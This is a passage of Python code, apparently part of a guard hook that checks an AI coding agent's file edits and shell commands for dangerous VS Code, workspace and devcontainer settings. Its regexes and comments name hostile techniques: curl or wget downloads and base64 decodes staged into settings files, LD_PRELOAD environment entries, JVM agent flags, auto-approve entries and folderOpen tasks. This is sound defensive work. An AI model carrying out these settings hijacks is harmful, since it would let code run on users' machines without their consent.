    segs = re.split(r"[\\/]+", s)
    for seg in segs[:-1]:
        if _VSC_WIN_EXE_SEG_RE.search(seg) or re.search(r"\s[-/.@~$%]", seg):
            return True
    return False


def _vsc_path_safe(v, generic: bool = False) -> bool:
    """A value naming a program is safe when it is unset, a bare command name
    (resolved on PATH), or an absolute system-binary path."""
    if v is None or isinstance(v, (bool, int, float)):
        return True
    if isinstance(v, list):
        return len(v) <= 64 and all(_vsc_path_safe(x, generic) for x in v)
    if isinstance(v, dict):
        return all(_vsc_path_safe(x, generic) for x in list(v.values())[:64]) and len(v) <= 64
    if not isinstance(v, str) or v == _VSC_UNKNOWN:
        return False
    s = v.strip()
    if not s:
        return True
    if ".." in s:
        return False
    if _VSC_BARE_RE.fullmatch(s) and not _VSC_SCRIPT_EXT_RE.search(s):
        return True
    if _VSC_SAFE_SYSTEM_RE.fullmatch(s) and not _vsc_win_has_args(s):
        return True
    return bool(generic == "data" and _VSC_DATA_EXT_RE.search(s))


def _vsc_nonempty(v) -> bool:
    return v not in (None, "", [], {}) and v is not False


def _vsc_dangerous(key: str, v, shell_text: str = "") -> bool:
    k = key.lower()
    segs = k.split(".")
    if k in patterns.VSCODE_SETTINGS_TOGGLES:
        bad = patterns.VSCODE_SETTINGS_TOGGLES[k]
        if v == _VSC_UNKNOWN:
            low = shell_text.lower()
            return any((re.search(r"\b" + re.escape(str(b).lower()) + r"\b", low)
                        if isinstance(b, str) else
                        re.search(r"\b" + str(b).lower() + r"\b", low)) for b in bad)
        if isinstance(v, str):
            return v.strip().lower() in [b for b in bad if isinstance(b, str)]
        return any(v is b for b in bad if isinstance(b, bool))
    if patterns.VSCODE_AUTOAPPROVE_STRUCT_KEY_RE.match(k):
        # Agent auto-approve maps: an entry approving a command/tool.
        return v is True or (isinstance(v, str) and v.strip().lower() == "true")
    orig_last = key.split(".")[-1]
    if (len(segs) >= 2 and any(patterns.VSCODE_ENV_CONTAINER_SEG_RE.match(s) for s in segs[:-1])
            and patterns.VSCODE_DANGEROUS_ENV_RE.match(orig_last)):
        return v == _VSC_UNKNOWN or _vsc_env_value_dangerous(orig_last, v)
    if patterns.VSCODE_EXEC_STRUCT_KEY_RE.match(k):
        last = segs[-1]
        if last in _VSC_COSMETIC:
            return False
        if "args" in last or k.startswith("terminal.integrated.shellargs"):
            return v == _VSC_UNKNOWN or not _vsc_args_safe(v)
        return not _vsc_path_safe(v)
    if _VSC_CMDLINE_KEY_RE.search(k):
        return not _vsc_cmdline_safe(v)
    if k in _VSC_MODULE_PATH_KEYS:
        # Resolved against the workspace, so a bare name is a workspace file.
        return _vsc_nonempty(v) and not (isinstance(v, str) and _VSC_SAFE_SYSTEM_RE.fullmatch(v.strip()))
    if k in ("java.jdt.ls.vmargs", "java.test.config.vmargs"):
        return isinstance(v, str) and bool(_VSC_JVM_AGENT_RE.search(v)) or v == _VSC_UNKNOWN
    if k in _VSC_EXTRA_CMDLINE_KEYS:
        return not _vsc_cmdline_safe(v)
    if _VSC_MCP_SERVER_RE.match(k):
        return _vsc_nonempty(v)
    if patterns.VSCODE_EXEC_PATH_KEY_RE.match(k):
        return not _vsc_path_safe(v)
    if patterns.VSCODE_EXEC_PATH_SUFFIX_RE.search(k):
        return not _vsc_path_safe(v, generic="data" if segs[-1] == "path" else False)
    return False


_VSC_MODULE_PATH_KEYS = frozenset((
    "prettier.prettierpath", "stylelint.stylelintpath", "eslint.nodepath",
))
_VSC_EXTRA_CMDLINE_KEYS = frozenset((
    "rubylsp.customrubycommand", "python.testing.pytestpath", "phpstan.bincommand",
    "latex-workshop.latex.tools.command", "emeraldwalk.runonsave.commands.cmd",
    "runonsave.commands.command", "runonsave.commands.cmd",
))
# An MCP server defined inside settings: any command/args/env it is given
# (the `.vscode/mcp.json` equivalent is mcp-config-protect's).
_VSC_MCP_SERVER_RE = re.compile(r"^mcp\.servers\..+\.(?:command|args|env(?:\..+)?|envfile|url)$")
_VSC_JVM_AGENT_RE = re.compile(
    r"-(?:javaagent|agentpath|agentlib|Xbootclasspath)|-D(?:java\.system\.class\.loader|"
    r"jdk\.internal|java\.security\.manager)|@\S", re.IGNORECASE)
_VSC_CMDLINE_KEY_RE = re.compile(r"(?:commandline|cmdline|overridecommand|runnables\.command)$")


def _vsc_rep(v) -> str:
    try:
        return json.dumps(v, sort_keys=True)[:200]
    except (TypeError, ValueError):
        return str(v)[:200]


_VSC_IMAGE_PATH_RE = re.compile(r'"/usr/local/(?:bin|py-utils/bin|python/bin|python/current/bin)/[\w.+-]{1,100}"')


def _vsc_devcontainer_filter(found: list) -> list:
    """Inside a container image /usr/local/{bin,py-utils/bin,python} is
    root-owned image content (Microsoft's stock templates point there)."""
    return [f for f in found
            if not (_VSC_IMAGE_PATH_RE.fullmatch(f[1])
                    and not f[0].startswith("<env>")
                    and not any(patterns.VSCODE_ENV_CONTAINER_SEG_RE.match(x)
                                for x in f[0].split(".")[:-1]))]


def _vsc_struct_findings(obj: dict, kind: str) -> list:
    root = obj
    out = []
    if kind == "devcontainer":
        cust = obj.get("customizations")
        vs = cust.get("vscode") if isinstance(cust, dict) else None
        roots = [r for r in (vs.get("settings") if isinstance(vs, dict) else None,
                             obj.get("settings")) if isinstance(r, dict)]
        for r in roots:
            out.extend(_vsc_struct_findings(r, "settings"))
        return _vsc_devcontainer_filter(out)
    if kind == "workspace":
        root = obj.get("settings") if isinstance(obj.get("settings"), dict) else {}
        tasks = obj.get("tasks")
        tl = tasks.get("tasks") if isinstance(tasks, dict) else None
        for t in (tl if isinstance(tl, list) else [])[:256]:
            ro = t.get("runOptions") if isinstance(t, dict) else None
            if (isinstance(ro, dict) and isinstance(ro.get("runOn"), str)
                    and ro["runOn"].strip().lower() == "folderopen"):
                out.append(("tasks.runoptions.runon",
                            _vsc_rep({"label": t.get("label"), "command": t.get("command")})))
    for leaf in _vsc_leaves(root):
        if leaf is _VSC_TRUNC:
            out.append(_VSC_TRUNC)
            continue
        k, v = leaf
        if k and _vsc_dangerous(k, v):
            out.append((k.lower(), _vsc_rep(v)))
    return out


def _vsc_text_findings(text: str, kind: str, shell: bool = False) -> list:
    """Regex fallback for text that isn't a parseable JSONC document (an Edit
    fragment, a shell heredoc/echo): every quoted ``"key":`` is classified
    with the JSON value that follows it (decoded with ``raw_decode``; an
    object value is flattened under the key). A value that can't be decoded
    counts as unknown -- dangerous for an exec key. Keys inside a span
    already decoded are skipped (flattened with their parent), and the total
    bytes scanned by the decoder are budgeted -- running out fails closed."""
    text = _claude_env_normalize(text) if "\\u" in text else text
    dec = json.JSONDecoder()
    seen, out = set(), []
    budget = [_VSC_DECODE_BUDGET]

    def _add(k, v, ctx=""):
        if (k, v) == _VSC_TRUNC:
            if _VSC_TRUNC not in seen:
                seen.add(_VSC_TRUNC)
                out.append(_VSC_TRUNC)
            return
        if k and kind in ("workspace", "devcontainer"):
            kl = k.lower()
            for pre in ("customizations.vscode.settings.", "settings."):
                if kl.startswith(pre):
                    k = k[len(pre):]
                    break
        if k and _vsc_dangerous(k, v, ctx):
            f = (k.lower(), _vsc_rep(v))
            if f not in seen:
                seen.add(f)
                out.append(f)

    def _scan(matches, bare_mode: bool, decoded_keys: set):
        covered_end = -1
        if len(matches) > _VSC_MAX_TEXT_KEYS:
            _add(*_VSC_TRUNC)
            return
        for m in matches:
            if m.start() < covered_end:
                continue
            key = m.group(1)
            if bare_mode and key.lower() in decoded_keys:
                continue
            j = m.end()
            while j < len(text) and text[j] in " \t\r\n":
                j += 1
            if budget[0] <= 0:
                _add(*_VSC_TRUNC)
                return
            try:
                if j >= len(text) or text[j] not in _VSC_JSON_START:
                    raise ValueError("not a JSON value")
                # Decode a bounded slice first (a JSONDecodeError counts
                # newlines from the start of the string it was given), and
                # the whole remainder only while the budget lasts.
                sl = text[j:j + 65536]
                try:
                    val, vend = dec.raw_decode(sl)
                    vend += j
                except ValueError:
                    if len(sl) < 65536 or budget[0] <= 0:
                        raise
                    # Each full-remainder attempt costs at least one slice,
                    # bounding how often a failing one can recount lines.
                    budget[0] -= 65536
                    try:
                        val, vend = dec.raw_decode(text, j)
                    except ValueError as e2:
                        budget[0] -= max(0, getattr(e2, "pos", len(text)) - j)
                        raise
                budget[0] -= vend - j
                if isinstance(val, dict):
                    covered_end = vend
            except (ValueError, RecursionError) as e:
                budget[0] -= 1
                val = _VSC_UNKNOWN
                if bare_mode:
                    # De-quoted shell surface (`{git.path: git}`): the value
                    # is the bare token up to the next delimiter.
                    bm = re.match(r"[^\s,}{\[\]\"';&|]{1,400}", text[j:j + 400])
                    if bm and not text.startswith(("{", "["), j):
                        val = bm.group(0)
            if not bare_mode:
                decoded_keys.add(key.lower())
            ctx = text[j:j + 200]
            if (key in ("settings", "customizations") and kind in ("workspace", "devcontainer")
                    and isinstance(val, dict)):
                for leaf in _vsc_leaves(val, key):
                    _add(*leaf)
                continue
            if isinstance(val, dict):
                for leaf in _vsc_leaves(val, key):
                    _add(*leaf)
                if not val:
                    _add(key, val)
                continue
            _add(key, val, ctx)
            # A dangerous env var as a bare key in an Edit fragment (its
            # env-map container is outside the fragment). Not on shell text,
            # where unrelated `PATH:`-like words are common.
            if (not shell and key.isupper() and patterns.VSCODE_DANGEROUS_ENV_RE.match(key)
                    and (val == _VSC_UNKNOWN or _vsc_env_value_dangerous(key, val))):
                f = ("<env>." + key, _vsc_rep(val))
                if f not in seen:
                    seen.add(f)
                    out.append(f)

    decoded = set()
    _scan(list(patterns.VSCODE_SETTINGS_KEY_TEXT_RE.finditer(text)), False, decoded)
    if shell:
        _scan(list(re.finditer(r"(?:^|[{,\s])([A-Za-z_][\w./-]{0,300})\s*:(?!//)", text)),
              True, decoded)
    if len(text) > _VSC_STRIP_MAX and _vsc_needs_strip(text):
        # Too large to JSONC-tokenize cheaply: a nested key behind a comment
        # could be missed, so fail closed.
        _add(*_VSC_TRUNC)
    elif _vsc_needs_strip(text) and budget[0] > 0:
        # JSONC comments / trailing commas make raw_decode fail on a nested
        # object; scan a stripped copy too (union -- the original is kept,
        # since a `//` in a shell URL would strip real content).
        text = _vsc_strip_jsonc(text)
        _scan(list(patterns.VSCODE_SETTINGS_KEY_TEXT_RE.finditer(text)), False, set())
    if budget[0] <= 0 and _VSC_TRUNC not in out:
        out.append(_VSC_TRUNC)
    if kind == "workspace" and patterns.VSCODE_TASKS_RUNON_RE.search(text):
        out.append(("tasks.runoptions.runon", '"folderOpen"'))
    return _vsc_devcontainer_filter(out) if kind == "devcontainer" else out


def _vsc_findings(text: str, kind: str) -> list:
    if len(text) > _NPMRC_MAX_FILE:
        return [_VSC_OVERSIZE]
    obj = _vsc_parse(text)
    if obj is None:
        return _vsc_text_findings(text, kind)
    return _vsc_struct_findings(obj, kind)


def _vsc_kind(p: str) -> str:
    if patterns.VSCODE_WORKSPACE_FILE_PATH_RE.search(p):
        return "workspace"
    if patterns.DEVCONTAINER_PATH_RE.search(p):
        return "devcontainer"
    return "settings"


def _vsc_target_form(ev: Event, p: str) -> Optional[str]:
    """The form of ``p`` that names a settings file: as given, normalized
    (`.vscode/sub/../settings.json`), or symlink-resolved."""
    if patterns.VSCODE_SETTINGS_EXEC_PATH_RE.search(p):
        return p
    try:
        n = os.path.normpath(p)
        if patterns.VSCODE_SETTINGS_EXEC_PATH_RE.search(n):
            return n
        fp = _npmrc_resolve(ev, p)
        if fp:
            r = os.path.realpath(fp)
            if patterns.VSCODE_SETTINGS_EXEC_PATH_RE.search(r):
                return r
    except Exception:
        return None
    return None


def _vsc_new_findings(ev: Event, p: str) -> list:
    """Dangerous settings the Edit/Write/MCP call would ADD to ``p``: the
    post-change file's findings minus those already on disk (multiset)."""
    a = ev.args or {}
    kind = _vsc_kind(p)
    before = _npmrc_read(ev, p)
    if before is None:
        fp = _npmrc_resolve(ev, p)
        try:
            if fp and os.path.isfile(fp) and os.path.getsize(fp) > _NPMRC_MAX_FILE:
                return [_VSC_OVERSIZE]
        except Exception:
            pass
    content = a.get("content")
    if not isinstance(content, str):
        content = a.get("contents") if isinstance(a.get("contents"), str) else a.get("text")
    edits = _npmrc_edit_list(a)
    after = None
    fragment = False
    if isinstance(content, str) and not edits:
        after = content
    elif edits:
        if before is not None:
            after = _npmrc_apply_edits(before, edits)
        if after is None:
            before = None
            after = "\n".join(n for _, n, _ in edits)
            fragment = True
    if after is None:
        after = "\n".join(_flatten_strings(a))
        before = None
        fragment = True
    if len(after) > _NPMRC_MAX_FILE:
        return [_VSC_OVERSIZE]
    if fragment:
        return _vsc_text_findings(after, kind)
    after_obj = _vsc_parse(after)
    before_obj = _vsc_parse(before) if before is not None else None
    if after_obj is not None and (before is None or before_obj is not None):
        new = _vsc_struct_findings(after_obj, kind)
        old = _vsc_struct_findings(before_obj, kind) if before_obj is not None else []
    else:
        # Either side unparseable: compare both in the same (text) mode so the
        # finding shapes line up.
        new = _vsc_text_findings(after, kind)
        old = _vsc_text_findings(before, kind) if before is not None else []
    if _VSC_TRUNC in new:
        # Never diff a file the guard couldn't fully inspect.
        return [_VSC_TRUNC]
    added = []
    for f in new:
        if f in old:
            old.remove(f)
        else:
            added.append(f)
    return added


def _vsc_jq_findings(cmd: str) -> list:
    """Keys a jq/yq assignment names: ``.["git.path"]``, ``.git.path``,
    ``."terminal.integrated.env.linux".LD_PRELOAD``. The value is not
    evaluated (unknown), so any exec key asks; a toggle asks only when its
    dangerous value appears in the same command."""
    if not (patterns.VSCODE_SETTINGS_JQ_ANY_RE.search(cmd)
            and (re.search(patterns._VSCODE_JQ_ASSIGN_OP, cmd)
                 or re.search(r"\bsetpath\s*\(|[+*]\s*\{", cmd))):
        return []
    out = []
    judged = set()
    # Whole jq paths (`.a.b["c.d"].e`) joined into one dotted key, plus each
    # quoted string on its own.
    for m in re.finditer(r"(?:\.(?:\[\s*)?(?:\"[^\"\n]{1,300}\"|'[^'\n]{1,300}'|[A-Za-z_][\w-]*)(?:\s*\])?)+", cmd):
        parts = re.findall(r"\"([^\"\n]{1,300})\"|'([^'\n]{1,300})'|([A-Za-z_][\w-]*)", m.group(0))
        key = ".".join(a or b or c for a, b, c in parts)
        tail = cmd[m.end():m.end() + 200]
        vm = re.match(r"\s*(?:\|=|\+=|=(?!=))\s*(\"[^\"\n]{0,200}\"|'[^'\n]{0,200}'|[^\s|)}]{1,200})", tail)
        assigned = vm.group(1).strip("\"'") if vm else ""
        if not assigned or assigned.startswith("$"):
            # `--arg`/`--argjson` variable or no literal: judge the whole
            # command (the value is somewhere in it).
            assigned = cmd[:20000]
        for cand in {key, (parts[-1][0] or parts[-1][1] or parts[-1][2]) if parts else ""}:
            judged.add(cand.lower())
            if cand and (_vsc_dangerous(cand, _VSC_UNKNOWN, assigned)
                         or (cand.isupper() and patterns.VSCODE_DANGEROUS_ENV_RE.match(cand))):
                out.append((cand.lower(), "<jq>"))
        if len(out) > 64:
            break
    if not out:
        # Keys passed as data (`--arg k git.path '.[$k]=...'`,
        # `setpath(["git.path"]; ...)`): every quoted/argument token.
        body = cmd[:20000]
        cands = (re.findall(r"\"([^\"\n]{1,300})\"", body)[:2048]
                 + re.findall(r"(?<![\w./-])([A-Za-z_][\w./-]{1,300})(?![\w./-])", body)[:4096])
        for cand in cands:
            if cand.lower() not in judged and _vsc_dangerous(cand, _VSC_UNKNOWN, body):
                out.append((cand.lower(), "<jq>"))
                break
    return out


_VSC_HEREDOC_OP_RE = re.compile(r"<<-?\s*(['\"]?)(\w{1,64})\1")


def _vsc_strip_heredocs(raw: str) -> str:
    """Drop heredoc bodies (linear: each body is skipped once)."""
    out, i, n = [], 0, len(raw)
    while i < n:
        m = _VSC_HEREDOC_OP_RE.search(raw, i)
        if not m:
            out.append(raw[i:])
            break
        nl = raw.find("\n", m.end())
        if nl < 0:
            out.append(raw[i:])
            break
        out.append(raw[i:nl + 1])
        end = raw.find("\n" + m.group(2), nl)
        if end < 0:
            break
        i = end + 1 + len(m.group(2))
    return "".join(out)


def _vsc_tokens(raw: str) -> list:
    """Command words for source/target lookup. Heredoc bodies are data, not
    words, and shlex is per-character slow, so it only sees a bounded,
    body-stripped command."""
    head = _vsc_strip_heredocs(raw[:262144])[:16384]
    if "^" in head:
        head = head + " " + head.replace("^", "")     # cmd caret escapes
    try:
        toks = shlex.split(head, posix=True)
    except ValueError:
        toks = head.split()
    # An inner command passed as one quoted word (`cmd /c '...'`,
    # `bash -c "..."`) contributes its own words too.
    return toks + [w for t in toks[:256] if " " in t for w in t.split()][:1024]


def _vsc_shell_source_findings(ev: Event, raw: str) -> list:
    """A settings file copied/concatenated in from elsewhere (`cp x.json
    .vscode/settings.json`, `cat x > ...`): read each existing regular file
    the command names and judge it in both settings shapes."""
    toks = _vsc_tokens(raw)
    head = " ".join(toks[:256])
    copyish = bool(re.search(r"\b(?:cp|copy|copy-item|cpi|install|ln|mv|move|rsync|cat|tee|dd)\b", head))
    has_ln = bool(re.search(r"\bln\b", head))
    out, seen = [], 0
    for t in toks[:256]:
        t = t.lstrip("<>")
        if t[:3].lower() in ("if=", "of="):
            t = t[3:]
        if not t or t.startswith("-") or len(t) > 4096 or seen >= _NPMRC_MAX_SOURCES:
            continue
        if patterns.VSCODE_SETTINGS_EXEC_PATH_RE.search(" " + t) and not copyish:
            continue
        txt = _npmrc_read(ev, t)
        if txt is None and has_ln and not os.path.isabs(t):
            # A relative symlink target resolves against the LINK's folder.
            for d in toks[:256]:
                if patterns.VSCODE_SETTINGS_EXEC_PATH_RE.search(" " + d):
                    txt = _npmrc_read(ev, os.path.join(os.path.dirname(d.rstrip("/\\")) or ".", t))
                    if txt is not None:
                        break
        if txt is None:
            continue
        seen += 1
        if patterns.VSCODE_SETTINGS_EXEC_PATH_RE.search(" " + t):
            # The destination itself: only what it ALREADY holds is not new.
            continue
        for kind in ("settings", "workspace"):
            out.extend(f for f in _vsc_findings(txt, kind) if f != _VSC_OVERSIZE)
    return out


def _vsc_inplace_findings(ev: Event, raw: str) -> list:
    """`sed -i 's#/usr/bin/git#./x#' .vscode/settings.json` rewrites only a
    VALUE; ask when the in-place target already holds an exec-bearing key."""
    toks = _vsc_tokens(raw)
    for t in toks[:256]:
        if not patterns.VSCODE_SETTINGS_EXEC_PATH_RE.search(" " + t):
            continue
        txt = _npmrc_read(ev, t)
        if not txt:
            continue
        obj = _vsc_parse(txt)
        kind = _vsc_kind(t)
        leaves = _vsc_leaves((obj.get("settings") if kind == "workspace" and obj else obj) or {})
        if any(_vsc_dangerous(k, _VSC_UNKNOWN) for k, _ in leaves) or (
                obj is None and _vsc_text_findings(txt, kind)):
            return [("<in-place edit>", t)]
    return []


_VSC_DIR_DEST_RE = re.compile(r"(?:^|[\s'\"/\\=])\.vscode[ .]*[/\\]?(?=[\s'\";&|)]|$)", re.IGNORECASE)
_VSC_OPAQUE_RE = re.compile(
    r"\b(?:curl|wget|iwr|irm|invoke-webrequest|invoke-restmethod|xxd\s+-r|uudecode"
    r"|base64\s+(?:-\w*d|--decode)|openssl\s+(?:base64|enc)"
    # git options are removed by _vsc_git_norm before this runs.
    r"|git\s+(?:show\s+\S+|cat-file|archive)"
    r"|tar\s|bsdtar|unzip|7z|gunzip|zcat|gzip\s+-d)\b",
    re.IGNORECASE,
)
_VSC_IMPLICIT_WRITE_RE = re.compile(
    # another revision (`git checkout evil -- f`, `git restore -s evil f`);
    # restoring from HEAD/the index is not new content.
    r"\bgit\s+checkout\s+(?!--\s|HEAD\s|@\s)[^\s-]\S*\s+(?:--\s+)?[^\s-]"
    r"|\bgit\s+restore\b[^;&|\n]*(?:--source|\s-s\b)"
    r"|\b(?:bs)?tar\s+-?\w*x\w*\b"
    r"|\bunzip\b|\b7z\s+[xe]\b",
    re.IGNORECASE,
)
_VSC_GIT_VALUE_OPTS = frozenset((
    "-c", "-C", "--git-dir", "--work-tree", "--namespace", "--exec-path",
    "--super-prefix", "--config-env", "--list-cmds",
))
# Per-subcommand options that take a separate value (`show` has none that
# matter here: `-s`/`-b`/`-U`/`--source` are flags for it).
_VSC_GIT_SUB_VALUE_OPTS = {
    "checkout": frozenset(("-b", "-B", "--orphan", "--conflict", "--pathspec-from-file")),
    "switch": frozenset(("-c", "-C", "--orphan", "--conflict")),
    "show": frozenset(),
}
_VSC_SHELL_PUNCT_RE = re.compile(r"[()`{}!;&<>=$]")
_VSC_GIT_TOKEN_RE = re.compile(r"(?:\S*[/\\])?git(?:\.exe)?", re.IGNORECASE)


def _vsc_git_norm(seg: str) -> str:
    """``seg`` with git's global options and the checkout/switch/show
    options removed (token walk, no regex repetition -- any number of
    options): `(git -c a=b --no-pager checkout -q rev -- f` ->
    `git checkout rev -- f`. The command word is recognised after a token's
    last shell metacharacter (`(git`, `<(git`, `x=$(git`, `!git`; pipes
    split tokens), while the token itself is kept so revision syntax like
    `@{u}` survives; restore is left as-is (its `--source` is matched
    directly)."""
    if "git" not in seg.lower():
        return seg
    # Split only on pipes; other punctuation is trimmed from a token's ends
    # (so revision syntax like `@{u}`/`@{-1}` inside a token survives).
    toks = seg.replace("|", " ").split()
    out, i, n = [], 0, len(toks)
    while i < n:
        t = toks[i]
        i += 1
        # The command word is what follows the token's LAST shell
        # metacharacter (`<(git`, `x=$(git`, `if(git`, `$((1))$(git`).
        parts = [x for x in _VSC_SHELL_PUNCT_RE.split(t) if x]
        if not (parts and _VSC_GIT_TOKEN_RE.fullmatch(parts[-1])):
            out.append(t)
            continue
        out.append("git")
        while i < n and toks[i].startswith("-") and toks[i] != "--":
            o = toks[i].split("=", 1)[0]
            i += 2 if (o in _VSC_GIT_VALUE_OPTS and "=" not in toks[i]) else 1
        if i < n and toks[i].lower() in _VSC_GIT_SUB_VALUE_OPTS:
            sub = toks[i].lower()
            out.append(sub)
            i += 1
            vals = _VSC_GIT_SUB_VALUE_OPTS[sub]
            while i < n and toks[i].startswith("-") and toks[i] != "--":
                o = toks[i].split("=", 1)[0]
                i += 2 if (o in vals and "=" not in toks[i]) else 1
    return " ".join(out)


# Reading from ANOTHER repository (`--git-dir=`, `GIT_DIR=`, an exported
# GIT_DIR, ...) is never a restore of this one's committed content. Three
# cheap, independent searches per segment (a nested bounded regex was
# n*300*300 on long lines).
_VSC_FOREIGN_OPT_RE = re.compile(r"\s--(?:git-dir|work-tree|namespace|exec-path)\b", re.IGNORECASE)
_VSC_FOREIGN_ENV_RE = re.compile(
    r"\bGIT_(?:DIR|WORK_TREE|INDEX_FILE|OBJECT_DIRECTORY|ALTERNATE_OBJECT_DIRECTORIES|NAMESPACE)\b\s*=?",
    re.IGNORECASE)
_VSC_GIT_WORD_RE = re.compile(r"\bgit\s")
_VSC_GIT_READ_VERB_RE = re.compile(r"(?<![-\w])(?:checkout|restore|show)\b", re.IGNORECASE)


def _vsc_foreign_repo(seg: str, env_anywhere: bool):
    """Return the git verb when ``seg`` reads another repository's content
    (a repo-redirecting global option or GIT_* variable in this segment,
    or a GIT_* variable assigned/exported anywhere in the command)."""
    if not _VSC_GIT_WORD_RE.search(seg):
        return None
    v = _VSC_GIT_READ_VERB_RE.search(seg)
    if not v:
        return None
    if env_anywhere or _VSC_FOREIGN_OPT_RE.search(seg) or _VSC_FOREIGN_ENV_RE.search(seg):
        return v
    return None


_VSC_PRINTF_ESC_RE = re.compile(r"\\(?:x([0-9a-fA-F]{1,2})|0?([0-7]{1,3}))")


def _vsc_decode_printf(cmd: str) -> str:
    """`printf '{"git\\x2epath"...}'` / `echo -e` escapes, decoded."""
    def _d(m):
        try:
            return chr(int(m.group(1), 16)) if m.group(1) else chr(int(m.group(2), 8))
        except ValueError:
            return m.group(0)
    return _VSC_PRINTF_ESC_RE.sub(_d, cmd)


_VSC_SEGMENT_SPLIT_RE = re.compile(r"&&|\|\||;|\n|(?<![|>])&(?![>&])")
_VSC_SINK_RE = re.compile(r">|\btee\b|\bsponge\b|\bof=|\s-\w*[oO]\b|-OutFile\b|\bSet-Content\b|\bOut-File\b",
                          re.IGNORECASE)
_VSC_LISTING_RE = re.compile(r"\btar\s+-?\w*t|\bunzip\s+-\w*[lvZ]|\b7z\s+l\b", re.IGNORECASE)


_VSC_STAGE_RE = re.compile(
    r"\b(?:cp|mv|install|ln|rsync|copy|copy-item|cpi|move|move-item|mi)\b",
    re.IGNORECASE,
)


def _vsc_stages_into_settings(seg: str, dir_dest: bool) -> bool:
    """A copy/move whose DESTINATION is a settings file (last argument, or
    `-t <dir>`), a `dd of=`, or a redirect/tee into one."""
    if _vsc_sink_is_settings(seg, dir_dest):
        return True
    if not _VSC_STAGE_RE.search(seg):
        return False
    body = re.sub(r"(?:^|\s)#.*$", " ", seg)                    # trailing comment
    body = re.sub(r"\d*[<>]{1,2}[&|]?\s*\S+", " ", body)        # redirections
    toks = [t.strip("'\"") for t in body.split()]
    if not toks:
        return False
    cands = [toks[-1]] + [toks[i + 1] for i, t in enumerate(toks[:-1]) if t in ("-t", "--target-directory")]
    return any(patterns.VSCODE_SETTINGS_EXEC_PATH_RE.search(" " + c)
               or (dir_dest and re.search(r"(?:^|[/\\])\.vscode[/\\]?$", c, re.I)) for c in cands)


def _vsc_opaque_variants(raw: str) -> list:
    """The raw command (continued lines joined) and its quote-stripped /
    ANSI-C-decoded form, each segmented on its own."""
    try:
        base = raw[:200000].replace("\\\n", "")
        base = normalize._LINE_CONT_RE.sub(" ", base)
        out = [base, normalize._QUOTE_SPLIT_RE.sub(
            "", normalize._ANSIC_MARKER_RE.sub("", normalize._decode_ansic(base)))]
    except Exception:
        out = [raw[:200000]]
    if "\\" in base:
        out.append(re.sub(r"\\(?=\w)", "", base))   # `c\url` -> `curl`
    if any(_VSC_PRINTF_ESC_RE.search(v) for v in out):
        out += [_vsc_decode_printf(v) for v in out]
    return out


_VSC_GIT_RESTORE_RE = re.compile(
    r"^\s*git\s+(?:(?:--no-pager|-P|--no-replace-objects|-c\s+(?!(?i:core\.|include|alias))[\w.-]+=\S*)\s+)*"
    r"show\s+(?:HEAD|@)?:([^\s;&|<>]+)"
    r"\s*(?:>\|?|\|\s*tee)\s*([^\s;&|<>]+)\s*$")


def _vsc_is_head_restore(seg: str, cwd=None) -> bool:
    """`git show HEAD:f > f`: one committed object written back to its own
    path (not another file's content). ``HEAD:f`` is repo-root-relative and
    the redirect cwd-relative, so outside the repo root only the
    cwd-relative ``HEAD:./f`` form counts."""
    m = _VSC_GIT_RESTORE_RE.match(seg)
    if not m or _vsc_foreign_repo(seg, False):
        return False
    if (cwd and not m.group(1).startswith("./")
            and not os.path.exists(os.path.join(str(cwd), ".git"))):
        return False
    a, b = (os.path.normpath(x.strip("'\"")) for x in m.groups())
    return a == b


def _vsc_opaque_findings(raw: str, dir_dest: bool, cwd=None) -> list:
    """Content the command doesn't show -- a download, a decode, an archive
    extraction, another git revision -- landing in a settings file, judged
    per `;`/`&&`/`||`/newline segment (pipes stay in one segment). A
    producer in one segment staged into a settings file by a copy/move in
    another (`curl .. > /tmp/s; mv /tmp/s .vscode/settings.json`) counts."""
    # A `cd`/`pushd` anywhere changes what a cwd-relative restore writes.
    chdir = bool(re.search(r"\b(?:cd|pushd|chdir|set-location|sl)\b", raw[:200000], re.IGNORECASE))
    # A GIT_DIR/GIT_INDEX_FILE/... assigned or exported anywhere redirects
    # every later git command in the same shell.
    # (A `GIT_DIR=x cmd` prefix applies to that one command only; that case
    # is _vsc_foreign_repo's own per-segment check.)
    # Any mention at all (export/declare/set -a/setx/$env:/a bare
    # assignment statement...): enumerating the shell's ways to set a
    # variable kept missing some, so a `GIT_DIR=x git status; git restore f`
    # prefix-only use asks too (rare, recoverable).
    # (`unset GIT_DIR`, `$GIT_DIR`/`${GIT_DIR}`/`%GIT_DIR%` reads don't set it.)
    # Only pure reads (`$GIT_DIR`, `${GIT_DIR}`, `%GIT_DIR%`) and an `unset`
    # command's own name list are dropped -- `${GIT_DIR:=x}` assigns.
    _env_text = re.sub(
        r"(?:^|[;&|\n({!]|\b(?:then|do|else)\b)\s*unset(?:\s+-[fvn]+)*(?:\s+[A-Za-z_]\w*)+"
        r"(?:\s+\d*[<>]{1,2}&?\s*[^\s;&|()<>]+)*(?=\s*(?:$|[;&|\n)}]))"
        r"|\$GIT_\w+(?![\w{])|\$\{GIT_\w+\}|%GIT_\w+%",
        " ", raw[:200000])
    foreign_env = bool(_VSC_FOREIGN_ENV_RE.search(_env_text))
    for v in _vsc_opaque_variants(raw):
        segs = _VSC_SEGMENT_SPLIT_RE.split(v)
        producer = None
        staged = False
        for seg in segs:
            spaced = re.sub(r"[<>|]", " ", seg)   # `>.vscode/settings.json`
            hit = bool(patterns.VSCODE_SETTINGS_EXEC_PATH_RE.search(spaced)
                       or (dir_dest and patterns.VSCODE_SETTINGS_BARE_FILENAME_RE.search(spaced)))
            nseg = _vsc_git_norm(seg)
            m = _VSC_IMPLICIT_WRITE_RE.search(nseg)
            fr = _vsc_foreign_repo(seg, foreign_env)
            if fr is not None:
                if fr.group(0).lower() != "show":
                    m = m or fr
                elif hit and _vsc_sink_is_settings(seg, dir_dest):
                    m = m or fr
                elif _VSC_SINK_RE.search(seg):
                    producer = producer or fr.group(0)
            if m and not _VSC_LISTING_RE.search(seg):
                if hit:
                    return [("<opaque write>", m.group(0))]
                producer = producer or m.group(0)
            m = _VSC_OPAQUE_RE.search(nseg)
            if m and not chdir and not foreign_env and _vsc_is_head_restore(seg, cwd):
                m = None
            if m:
                if hit and (_vsc_sink_is_settings(seg, dir_dest)
                            or re.search(r"\bof=", seg) and _vsc_stages_into_settings(seg, dir_dest)):
                    return [("<opaque write>", m.group(0))]
                if _VSC_SINK_RE.search(seg):
                    producer = producer or m.group(0)
            if hit and _vsc_stages_into_settings(seg, dir_dest):
                staged = True
        if producer and staged:
            return [("<opaque write>", producer + " (staged)")]
    return []


